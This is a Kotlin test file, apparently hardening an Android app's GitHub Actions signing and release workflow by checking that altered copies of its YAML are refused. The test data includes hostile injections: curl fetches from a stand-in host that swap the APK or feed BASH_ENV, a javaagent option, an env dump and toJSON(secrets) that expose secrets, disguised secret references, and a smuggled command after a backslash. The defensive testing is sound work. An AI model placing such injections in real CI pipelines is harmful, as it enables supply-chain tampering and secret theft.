        // N-1 to N-3 of its second review: the environment of the job and of the whole workflow too, and another JDK only by hand.
        val asked = mutableListOf<String>()
        fun caught(what: String, y: String) { if (jdk(y).isEmpty()) asked += what }
        for (bad in listOf("PATH: /opt/otro/bin:/usr/bin", "\"PATH\": /opt/otro/bin:/usr/bin", "JAVA_HOME: /opt/otro", "GRADLE_OPTS: -Dorg.gradle.java.home=/opt/otro", "GRADLE_OPTS: -javaagent:/opt/otro.jar", "JAVA_OPTS: -javaagent:/opt/otro.jar", "_JAVA_OPTIONS: -javaagent:/opt/otro.jar")) {
            for (job in jobs) caught("$job $bad", yaml.replaceFirst("\n  $job:\n", "\n  $job:\n    env:\n      $bad\n"))
            caught("the workflow $bad", yaml.replaceFirst("\nenv:\n", "\nenv:\n  $bad\n"))
        }
        for (job in jobs) {
            val at = yaml.indexOf("\n  $job:\n")
            val step = "        run: bash scripts/jdk.sh \"\$RUNNER_TEMP/jdk\"\n"
            caught("$job success()", yaml.substring(0, at) + yaml.substring(at).replaceFirst(step, "$step\n      - if: ${'$'}{{ success() || true }}\n        run: java -jar x.jar\n"))
        }
        for ((name, y) in workflows) assertTrue(name, otherJdk(y).isEmpty())
        caught("--otro-jdk", yaml.replaceFirst("\"\$RUNNER_TEMP/otra-carpeta-para-compilar\"", "\"\$RUNNER_TEMP/otra-carpeta-para-compilar\" --otro-jdk"))
        assertEquals(emptyList<String>(), asked)
        for (job in listOf("emulador", "emulador-canario")) {
            val at = yaml.indexOf("\n  $job:\n")
            val rest = yaml.substring(at).also { assertTrue(job, "&& steps.jdk.outcome == 'success' }}" in it) }
            assertTrue(job, jdk(yaml.substring(0, at) + rest.replaceFirst(" && steps.jdk.outcome == 'success' }}", " }}")).isNotEmpty())
        }
        // I-1: a job without the step that begins to run Java, by any of its names.
        for (job in withoutJava) for (bad in listOf("java Prueba", "java", "/usr/bin/java -version", "\"\$ANDROID_HOME/build-tools/37.0.0/d8\" x.jar", "d8 x.jar", "javac X.java", "jar xf x.jar", "gradle help", "x=\"\$(java Prueba)\"", "a | java Prueba")) {
            val at = yaml.indexOf("    steps:\n", yaml.indexOf("\n  $job:\n")) + "    steps:\n".length
            assertTrue("$job: $bad", jdk(yaml.substring(0, at) + "      - run: $bad\n\n" + yaml.substring(at)).isNotEmpty())
        }
        assertTrue(jdk(yaml.replace("          java -version\n", "")).isNotEmpty())
        assertTrue(jdk(yaml.replace(" -Porg.gradle.java.installations.auto-detect=false", "")).isNotEmpty())
        // The scripts do not choose one either.
        val choosers = File(repo, "scripts").walkTopDown().filter { f -> f.isFile && f.readLines().any { !it.trimStart().startsWith("#") && Regex("/usr/lib/jvm|JAVA_HOME_|JAVA_HOME=|GITHUB_ENV|GITHUB_PATH|org[.]gradle[.]java[.]home").containsMatchIn(it) } }
        assertEquals(listOf("jdk.sh"), choosers.map { it.name }.toList())
    }

    /** P6-2 of the review of P.6: whoever repeats the APK finds in the README the same versions as the CI. */
    @Test fun theReadmeHasTheVersionsOfTheCi() {
        val readme = File(repo, "README.md").readText()
        for (needed in listOf(exactJdk, "cargo install cargo-ndk --version 4.1.2 --locked", "(cd nucleo && rustup toolchain install)", "scripts/publicar/reproducir.sh")) assertTrue(needed, needed in readme)
        assertTrue("cargo install cargo-ndk --version 4.1.2 --locked" in yaml)
        assertTrue("jdkVersion=$exactJdk" in File(repo, "sdk-versions.properties").readLines())
    }

    /** m-1 of the review of P.4: the bytecode stays in 17 (DP-4), whatever JDK compiles it. */
    private fun bytecode(gradle: String): Set<String> =
        Regex("""\b(?:JvmTarget\.|JavaVersion\.)\w+|\bjvmToolchain\b""").findAll(gradle.lines().filter { !it.trimStart().startsWith("//") }.joinToString("\n")).map { it.value }.toSet()

    @Test fun theBytecodeStaysIn17() {
        val gradle = File(repo, "app/build.gradle.kts").readText()
        val expected = setOf("JavaVersion.VERSION_17", "JvmTarget.JVM_17")
        assertEquals(expected, bytecode(gradle))
        assertTrue(bytecode(gradle.replace("JvmTarget.JVM_17", "JvmTarget.JVM_21")) != expected)
        assertTrue(bytecode(gradle.replaceFirst("JavaVersion.VERSION_17", "JavaVersion.VERSION_21")) != expected)
        assertEquals(listOf("sourceCompatibility = JavaVersion.VERSION_17", "targetCompatibility = JavaVersion.VERSION_17"), gradle.lines().map { it.trim() }.filter { "Compatibility" in it })
    }

    @Test fun checkManifestReadsAnAab() {
        assertEquals(emptyList<String>(), readsAnAab(checkManifest))
        assertTrue(readsAnAab(checkManifest.replace("base/manifest/AndroidManifest.xml", "x")).isNotEmpty())
    }

    /** Task P.8 (B-3 and I-1 of the review of P.5): the step of publicar that puts the six files together, run. */
    @Test fun onlyWhatWasCheckedIsPublished() {
        fun sum(b: ByteArray) = java.security.MessageDigest.getInstance("SHA-256").digest(b).joinToString("") { "%02x".format(it) }
        val script = step(yaml, "publicar", "The six files, and what is published is what was checked")!!.dropWhile { "run:" !in it }.drop(1).joinToString("\n")
        val apk = "an APK".toByteArray()
        /** A source archive with these two texts. */
        fun archive(licence: String?): ByteArray {
            val dir = File(tmp.root, "archive").apply { deleteRecursively() }
            File(dir, "Clavero-3.0.0").mkdirs()
            licence?.let { File(dir, "Clavero-3.0.0/LICENSE").writeText(it) }
            File(dir, "Clavero-3.0.0/NOTICE").writeText("the notices")
            assertEquals(0, ProcessBuilder("tar", "-czf", "x.tar.gz", "Clavero-3.0.0").directory(dir).start().waitFor())
            return File(dir, "x.tar.gz").readBytes()
        }
        val source = archive("the licence")
        /** Its code and the names it leaves. */
        fun run(signed: String = sum(apk), sources: String = sum(source), change: (File) -> Unit = {}): Pair<Int, Set<String>> {
            val temp = File(tmp.root, "publicar-temp").apply { deleteRecursively() }
            File(temp, "firmado/Clavero.apk").apply { parentFile!!.mkdirs(); writeBytes(apk) }
            File(temp, "fuentes/Clavero-3.0.0-source.tar.gz").apply { parentFile!!.mkdirs(); writeBytes(source) }
            for (n in listOf("LICENSE.txt", "NOTICE.txt", "Clavero-3.0.0-source.tar.gz.sha256")) File(temp, "fuentes/$n").writeText("changed on the way")
            change(temp)
            val p = ProcessBuilder("bash", "-e", "-c", script).directory(tmp.root).redirectErrorStream(true).redirectOutput(File(tmp.root, "log"))
                .apply { environment() += mapOf("FIRMADO" to signed, "FUENTES" to sources, "RUNNER_TEMP" to temp.path, "GITHUB_REF_NAME" to "v3.0.0") }.start()
            assertTrue(p.waitFor(60, TimeUnit.SECONDS))
            val out = File(temp, "publicar")
            if (p.exitValue() == 0) assertEquals("the licence" to "the notices", File(out, "LICENSE.txt").readText() to File(out, "NOTICE.txt").readText())
            return p.exitValue() to out.list().orEmpty().toSet()
        }
        assertEquals(
            0 to setOf("Clavero-v3.0.0.apk", "Clavero-v3.0.0.apk.sha256", "Clavero-3.0.0-source.tar.gz", "Clavero-3.0.0-source.tar.gz.sha256", "LICENSE.txt", "NOTICE.txt"), run(),
        )
        assertTrue("another APK", run { File(it, "firmado/Clavero.apk").writeText("another") }.first != 0)
        assertTrue("another source archive", run { File(it, "fuentes/Clavero-3.0.0-source.tar.gz").writeText("another") }.first != 0)
        val without = archive(null)
        assertTrue("no licence", run(sources = sum(without)) { File(it, "fuentes/Clavero-3.0.0-source.tar.gz").writeBytes(without) }.first != 0)
        assertTrue("no APK", run { File(it, "firmado/Clavero.apk").delete() }.first != 0)
        for (bad in listOf("", sum(source), "${sum(byteArrayOf())}  /dev/null\n#", "${sum(apk)}\n")) assertTrue("APK: $bad", run(signed = bad).first != 0)
        for (bad in listOf("", sum(apk), "${sum(byteArrayOf())}  /dev/null\n#", "${sum(source)}\n")) assertTrue("source: $bad", run(sources = bad).first != 0)
    }

    /** The jobs that [names] wait for, and what those wait for, with themselves. */
    private fun chain(y: String, vararg names: String): Set<String> {
        val needs = lines(y).mapNotNull { (job, l) -> if (l.startsWith("    needs: [")) job!! to l.trim().removeSurrounding("needs: [", "]").split(", ") else null }.toMap()
        val found = mutableSetOf<String>()
        fun add(job: String) { if (found.add(job)) needs[job].orEmpty().forEach(::add) }
        names.forEach(::add)
        return found
    }

    /**
     * AP-6 and AP-7 of the audit of part P. Days can go by between two jobs of the chain, waiting for an approval: with ubuntu-latest
     * the second could have another image, and another gzip, and comprobar-firma would refuse the source archive after the signing.
     * GitHub gives a run 35 days, with 30 at most for an approval: no artifact goes away before. AP-2: the test apps, which look like
     * the real one, are not made on main, and nothing that signs or publishes waits for them. The copies of task 3.6 go away sooner
     * (copiesOf2x says when), and nothing waits for them either.
     */
    private fun acrossTheApproval(y: String): List<String> {
        val code = lines(y)
        val jobs = chain(y, "publicar", "comprobar-publicada")
        val problems = mutableListOf<String>()
        for (job in jobs) {
            val image = code.filter { it.first == job && it.second.startsWith("    runs-on:") }.map { it.second.trim() }
            if (image != listOf("runs-on: ubuntu-26.04")) problems += "$job: $image"
        }
        for ((job, l) in code.filter { it.first != "copias-2x" }) Regex("""retention-days:\s*(.*)""").find(l)?.let { if ((it.groupValues[1].trim().toIntOrNull() ?: 0) < 35) problems += "$job: ${l.trim()}" }
        for ((job, condition) in listOf("prueba-abort" to wholeRun, "prueba-campo" to offMain, "canario" to wholeRun, "copias-2x" to "$offMain && inputs.copias_2x")) {
            if (code.filter { it.first == job && it.second.startsWith("    if:") }.map { it.second.trim() } != listOf("if: $condition")) problems += "$job on main"
            if (job in jobs) problems += "the chain waits for $job"
        }
        return problems
    }

    @Test fun nothingOfTheChainChangesOrGoesAwayWhileItWaits() {
        assertEquals(
            setOf("build", "nucleo", "misma-so", "miri", "jvm-check", "reproducible", "ensayo-firma", "ensayo-publicar", "puerta", "firma", "comprobar-firma", "publicar", "comprobar-publicada"),
            chain(yaml, "publicar", "comprobar-publicada"),
        )
        assertEquals(emptyList<String>(), acrossTheApproval(yaml))
        fun altered(job: String, from: String, to: String): String {
            val at = yaml.indexOf("\n  $job:\n")
            return yaml.substring(0, at) + yaml.substring(at).also { assertTrue("$job: $from", from in it) }.replaceFirst(from, to)
        }
        for (job in chain(yaml, "publicar", "comprobar-publicada")) assertTrue(job, acrossTheApproval(altered(job, "runs-on: ubuntu-26.04", "runs-on: ubuntu-latest")).isNotEmpty())
        for (days in listOf("7", "34", "0", "\${{ vars.X }}")) assertTrue(days, acrossTheApproval(altered("firma", "retention-days: 35", "retention-days: $days")).isNotEmpty())
        assertTrue(acrossTheApproval(altered("build", "          if-no-files-found: error\n", "          if-no-files-found: error\n          retention-days: 5\n")).isNotEmpty())
        for (job in listOf("prueba-abort", "prueba-campo", "canario", "copias-2x")) {
            assertTrue(job, acrossTheApproval(altered(job, " && github.ref != 'refs/heads/main'", "")).isNotEmpty())
            assertTrue(job, acrossTheApproval(altered("firma", "ensayo-publicar, puerta]", "ensayo-publicar, puerta, $job]")).isNotEmpty())
        }
    }

    /** Task P.8: a job that hangs does not wait for the six hours of GitHub. */
    private fun withoutLimit(y: String): List<String?> {
        val code = lines(y)
        return code.mapNotNull { it.first }.distinct().filter { job -> code.none { it.first == job && Regex("""^    timeout-minutes: [1-9][0-9]*$""").matches(it.second) } }
    }

    @Test fun everyJobHasATimeLimit() {
        assertEquals(emptyList<String>(), withoutLimit(yaml))
        for (l in lines(yaml).map { it.second }.filter { it.startsWith("    timeout-minutes: ") }.toSet()) assertTrue(l, withoutLimit(yaml.replace("$l\n", "")).isNotEmpty())
    }

    private val checkTagOrder = File(repo, "scripts/check-tag-order.sh").let { if (it.isFile) it.readText() else "" }

    @Test fun theTagOrderScriptIsStrict() {
        assertEquals(emptyList<String>(), tagScript(checkTagOrder))
        assertTrue(tagScript(checkTagOrder.replace("(0|[1-9][0-9]*)\\.(0|[1-9][0-9]*)\\.(0|[1-9][0-9]*)\$", "[0-9]+\\.[0-9]+\\.[0-9]+\$")).isNotEmpty())
        assertTrue(tagScript(checkTagOrder.replace("git merge-base --is-ancestor", "true")).isNotEmpty())
        assertTrue(tagScript(checkTagOrder.replace("for t in \$earlier; do", "for t in \$prev; do")).isNotEmpty())
        assertTrue(tagScript(checkTagOrder.replace("grep -vxF", "grep -vx")).isNotEmpty())
        assertTrue(tagScript(checkTagOrder.replace("sort -V", "sort")).isNotEmpty())
    }

    @Test fun checkManifestMessagesNameTheKindOfFile() {
        assertEquals(emptyList<String>(), manifestMessages(checkManifest))
        assertTrue(manifestMessages("  fail \"--release con un APK debuggable\"").isNotEmpty())
    }

    /** The red of each case: a copy of the YAML with one protection taken out. */
    @Test fun eachCheckFailsOnAnAlteredCopy() {
        fun altered(from: String, to: String): String {
            assertTrue(from, from in yaml)
            return yaml.replaceFirst(from, to).also { assertTrue("the alteration changes the YAML", it != yaml) }
        }
        assertTrue(pinning(altered("actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "actions/checkout@v7")).isNotEmpty())
        assertTrue(readOnly(altered("  pull_request:\n", "  pull_request_target:\n")).isNotEmpty())
        assertTrue(readOnly(altered("permissions:\n  contents: read\n", "permissions: write-all\n")).isNotEmpty())
        assertTrue(readOnly(altered("permissions:\n  contents: read\n", "permissions:\n  contents: write\n")).isNotEmpty())
        // RA-7: `write` between quotes too.
        for (w in listOf("\"write\"", "'write'")) {
            assertTrue(w, readOnly(altered("  jvm-check:\n", "  jvm-check:\n    permissions:\n      contents: $w\n")).isNotEmpty())
        }
        assertTrue(secrets(altered("persist-credentials: false", "persist-credentials: true")).isNotEmpty())
        // RP5-2 of the repaso of P.5: a secret cut in two lines, which YAML joins, and cut before its braces.
        for (cut in listOf("\"\${{ sec\\\n        rets.SEGURI\\\n        DAD_KEY_PASSWORD }}\"", "\"\$\\\n        {{ github.token }}\"", "\"\${\\\n        { github.token }}\"")) {
            val copy = altered("  jvm-check:\n", "  jvm-check:\n    env:\n      X: $cut\n")
            assertTrue(cut, disguises(copy).isNotEmpty())
        }
        // Task P.5: [from] is changed in [job], and each copy has to be refused.
        fun refused(job: String, from: String, to: String) {
            val at = yaml.indexOf("\n  $job:\n") + 1
            assertTrue("$job: $from", at > 0 && yaml.indexOf(from, at) >= 0)
            assertTrue("$job: $to", secrets(yaml.substring(0, at) + yaml.substring(at).replaceFirst(from, to)).isNotEmpty())
        }
        val steps = "    steps:\n"
        for (job in listOf("build", "misma-so", "miri", "jvm-check", "reproducible", "ensayo-firma", "ensayo-publicar", "puerta", "comprobar-firma", "publicar", "comprobar-publicada")) {
            refused(job, steps, "    environment: firma\n$steps")
            refused(job, steps, "    env:\n      X: \${{ secrets.SEGURIDAD_KEY_PASSWORD }}\n$steps")
            refused(job, steps, "    env:\n      X: \${{ toJSON(secrets) }}\n$steps")
        }
        refused("build", steps, "    if: github.event_name != 'push'\n$steps")
        val needs = "    needs: [build, nucleo, misma-so, miri, jvm-check, reproducible, ensayo-firma, ensayo-publicar, puerta]\n"
        for (without in listOf("build", "nucleo", "misma-so", "miri", "jvm-check", "reproducible", "ensayo-firma", "ensayo-publicar", "puerta")) refused("firma", needs, needs.replace(Regex("$without, |, $without"), ""))
        refused("firma", "    environment: firma\n", "")
        refused("firma", "    if: ${trust.removeSurrounding("(", ")")}\n", "    if: always()\n")
        for (run in listOf("./gradlew :app:assembleRelease", "cargo build", "rustup show", "bash scripts/android-sdk.sh \"\$RUNNER_TEMP/android-sdk\"")) {
            refused("firma", "      - name: Sign\n", "      - run: $run\n\n      - name: Sign\n")
        }
        refused("firma", " --solo build-tools\n", "\n")
        refused("firma", "        run: bash scripts/publicar/firmar.sh", "        run: env; bash scripts/publicar/firmar.sh")
        refused("firma", "        if: always()\n", "")
        // An artifact unpacked over the checkout could bring its own firmar.sh.
        refused("firma", "          path: \${{ runner.temp }}/sin-firmar\n", "")
        refused("firma", " | sha256sum --check --strict\n", "\n")
        refused("comprobar-firma", "--huella \"\$UPLOAD_CERT_SHA256\"", "--huella \"\$UPLOAD_CERT_SHA256\" || true")
        // Task P.6: the same archive that is published, in another path, against the APK that build checked.
        refused("reproducible", "        run: bash scripts/publicar/reproducir.sh", "        run: true || bash scripts/publicar/reproducir.sh")
        refused("reproducible", "        run: bash scripts/publicar/fuentes.sh --control", "        run: echo bash scripts/publicar/fuentes.sh --control")
        refused("reproducible", " | sha256sum --check --strict\n\n      - name: The same", "\n\n      - name: The same")
        refused("reproducible", "          path: \${{ runner.temp }}/sin-firmar\n", "")
        // Task P.8. The chain: nothing in it may fail unseen, and only publicar writes.
        for (job in signingJobs.keys) {
            refused(job, "    runs-on: ubuntu-26.04\n", "    runs-on: ubuntu-26.04\n    continue-on-error: true\n")
            refused(job, "      - ", "      - continue-on-error: true\n        ")
        }
        refused("firma", "      contents: read\n", "      contents: write\n")
        assertTrue(readOnly(yaml.substringBefore("\n  firma:\n") + "\n  firma:\n" + yaml.substringAfter("\n  firma:\n").replaceFirst("contents: read", "contents: write")).isNotEmpty())
        val onlyTags = "    if: github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')\n"
        for (other in listOf(
            "", "    if: always()\n", "    if: startsWith(github.ref, 'refs/tags/v')\n",
            "    if: (startsWith(github.ref, 'refs/tags/v') && github.event_name == 'push') || (github.ref == 'refs/heads/main' && github.event_name == 'workflow_dispatch')\n",
        )) refused("publicar", onlyTags, other)
        for (without in listOf("build", "reproducible", "puerta", "firma", "comprobar-firma")) {
            val all = listOf("build", "reproducible", "puerta", "firma", "comprobar-firma")
            refused("publicar", "needs: [${all.joinToString(", ")}]", "needs: [${(all - without).joinToString(", ")}]")
        }
        refused("publicar", "      cancel-in-progress: false\n", "      cancel-in-progress: true\n")
        refused("publicar", "exec python3 -I ", "python3 ")
        refused("publicar", "          path: \${{ runner.temp }}/firmado\n", "")
        // B-3 of the review of P.5: the APK that is published is the one comprobar-firma saw.
        refused("publicar", "          sha256sum --check --strict \"\$apk.sha256\" \"\$fuentes.sha256\"\n", "")
        refused("publicar", "needs.comprobar-firma.outputs.sha256", "needs.build.outputs.sha256")
        refused("publicar", "      - name: Publish, whole", "      - run: curl -o \"\$RUNNER_TEMP/publicar/Clavero-v3.0.0.apk\" https://example.invalid/x\n\n      - name: Publish, whole")
        refused("comprobar-firma", "    outputs:\n      sha256: \${{ steps.firmado.outputs.sha256 }}\n", "")
        refused("comprobar-firma", "          suma=", "          curl -o \"\$RUNNER_TEMP/firmado/Clavero.apk\" https://example.invalid/x\n          suma=")
        refused("comprobar-firma", "bash scripts/check-manifest.sh --release", "bash scripts/check-manifest.sh")
        // I-3 of the review of P.5: the gate runs in every trusted run, and before the approval.
        refused("puerta", "    if: ${trust.removeSurrounding("(", ")")}\n", "    if: startsWith(github.ref, 'refs/tags/v')\n")
        refused("puerta", "exec bash scripts/publicar/puerta.sh", "bash scripts/publicar/puerta.sh || true")
        refused("puerta", "puerta.sh --resumen", "puerta.sh")
        // P8-1 of the review of P.8 (R24-3): what is approved late is looked at again, before the key and before the draft.
        val again = "      - name: Again, now that it was approved\n        env:\n          GITHUB_TOKEN: \${{ github.token }}\n        run: exec bash scripts/publicar/puerta.sh\n\n"
        for (job in listOf("firma", "publicar")) {
            refused(job, again, "")
            refused(job, "exec bash scripts/publicar/puerta.sh", "bash scripts/publicar/puerta.sh || true")
            refused(job, "          fetch-depth: 0\n", "")
        }
        refused("publicar", "      group: publicar\n", "      group: publicar-\${{ github.ref }}\n")
        // R24-2 of the director: signing is one approval, and publishing, which cannot be undone, another.
        for (other in listOf("", "    environment: firma\n", "    environment: otro\n")) refused("publicar", "    environment: publicacion\n", other)
        // P8-5: the archive is made again where no code of others has run.
        refused("comprobar-firma", "          echo \"\$FUENTES  ", "          echo \"\$(cut -d ' ' -f 1 \"\$RUNNER_TEMP\"/fuentes/*.sha256)  ")
        refused("comprobar-firma", "needs: [build, reproducible, firma]", "needs: [build, firma]")
        // P8-3: also when publicar failed after publishing, and never when nothing was to be published.
        val looks = "    if: \${{ !cancelled() && needs.comprobar-firma.result == 'success' && needs.publicar.result != 'skipped' }}\n"
        for (other in listOf("", "    if: always()\n", "    if: \${{ !cancelled() }}\n", "    if: false\n")) refused("comprobar-publicada", looks, other)
        // P.11, step 3: the real files go through the chain too, and nothing of it is skipped.
        refused("ensayo-publicar", "        run: python3 -I scripts/publicar/ensayo-publicar.py --sin-firmar", "        run: true || python3 -I scripts/publicar/ensayo-publicar.py --sin-firmar")
        refused("ensayo-publicar", "          path: \${{ runner.temp }}/sin-firmar\n", "")
        refused("ensayo-publicar", " | sha256sum --check --strict\n", "\n")
        // R24-2 of the director: what lets puerta.sh see whether publicacion asks someone.
        for (job in listOf("puerta", "firma", "publicar")) {
            refused(job, "      actions: read\n", "")
            refused(job, "      actions: read\n", "      actions: write\n")
        }
        refused("ensayo-publicar", "    needs: [build]\n", "    needs: [build]\n    if: github.event_name == 'workflow_dispatch'\n")
        // The token, in another step or another job; and anyone else who makes a release.
        refused("build", steps, "    env:\n      X: \${{ github.token }}\n$steps")
        refused("nucleo", steps, "    env:\n      X: \${{ github['token'] }}\n$steps")
        for (other in listOf(
            "      - uses: softprops/action-gh-release@3bb12739c298aeb8a4eeaf626c5b8d85266b0e65\n", "      - run: gh release create v3.0.0\n",
            "      - run: gh release edit v3.0.0 --draft=false\n", "      - run: gh api -X POST repos/x/y/releases\n",
        )) refused("nucleo", steps, "$steps$other")
        assertEquals(emptyList<String>(), publishers(yaml, scripts))
        for (bad in listOf("gh release upload v3.0.0 x", "curl -X POST https://api.github.com/repos/x/y/releases -d x", "curl https://uploads.github.com/x")) {
            assertTrue(bad, publishers(yaml, scripts + ("scripts/otro.sh" to bad)).isNotEmpty())
        }
        // The review of P.5. M-1: the same secret, written in another way.
        val sdk = "          sdk=\"\$RUNNER_TEMP/android-sdk\"\n"
        for (written in listOf("\${{ SECRETS.seguridad_key_password }}", "\${{ Secrets['x'] }}", "\${{ github.event.x }} seguridad_key_password", "\\u0073ecrets.x", "\\x73ecrets.x")) {
            refused("build", sdk, "$sdk          echo \"$written\"\n")
        }
        // M-2: what every job gets.
        val global = "\nenv:\n"
        assertTrue(global in yaml)
        for (line in listOf("BASH_ENV: \$(curl https://example.invalid/x)", "JAVA_TOOL_OPTIONS: -javaagent:/tmp/x.jar")) {
            assertTrue(line, secrets(yaml.replaceFirst(global, "$global  $line\n")).isNotEmpty())
        }
        assertTrue(secrets(yaml.replaceFirst("  workflow_dispatch:\n", "  workflow_dispatch:\n  workflow_run:\n    workflows: [x]\n")).isNotEmpty())
        assertTrue(secrets(yaml.trimEnd() + "\n\ndefaults:\n  run:\n    shell: sh\n").isNotEmpty())
        // B-6: for bash, «\ #» is an argument, and what goes after it runs; and a comment after «\» cuts the command.
        refused("comprobar-firma", "Clavero-sin-firmar.apk\" \\\n", "Clavero-sin-firmar.apk\" \\ # ; exit 0\n")
        refused("comprobar-firma", "            --firmado \"\$RUNNER_TEMP", "            # x\n            --firmado \"\$RUNNER_TEMP")
        assertTrue(secrets(yaml.trimEnd() + "\n\n  play-bundle:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ./gradlew :app:bundleRelease\n").isNotEmpty())
        assertTrue(certificate(altered("45621DA9", "45621DA8"), publicar).isNotEmpty())
        // Decision R27: the key of what was published up to 2.1.2 does not sign any more.
        assertTrue(certificate(altered("45621DA96189D23D3E6B25D16A24854F562EC99BD1A001255F21187CD77989D8", OLD_UPLOAD_CERT), publicar).isNotEmpty())
        assertTrue(certificate(altered("--huella \"\$UPLOAD_CERT_SHA256\"", "--huella C0014DF66F103A436485115FE0880512C9F05DB39E0E3A94D659997EE9411834"), publicar).isNotEmpty())
    }
}
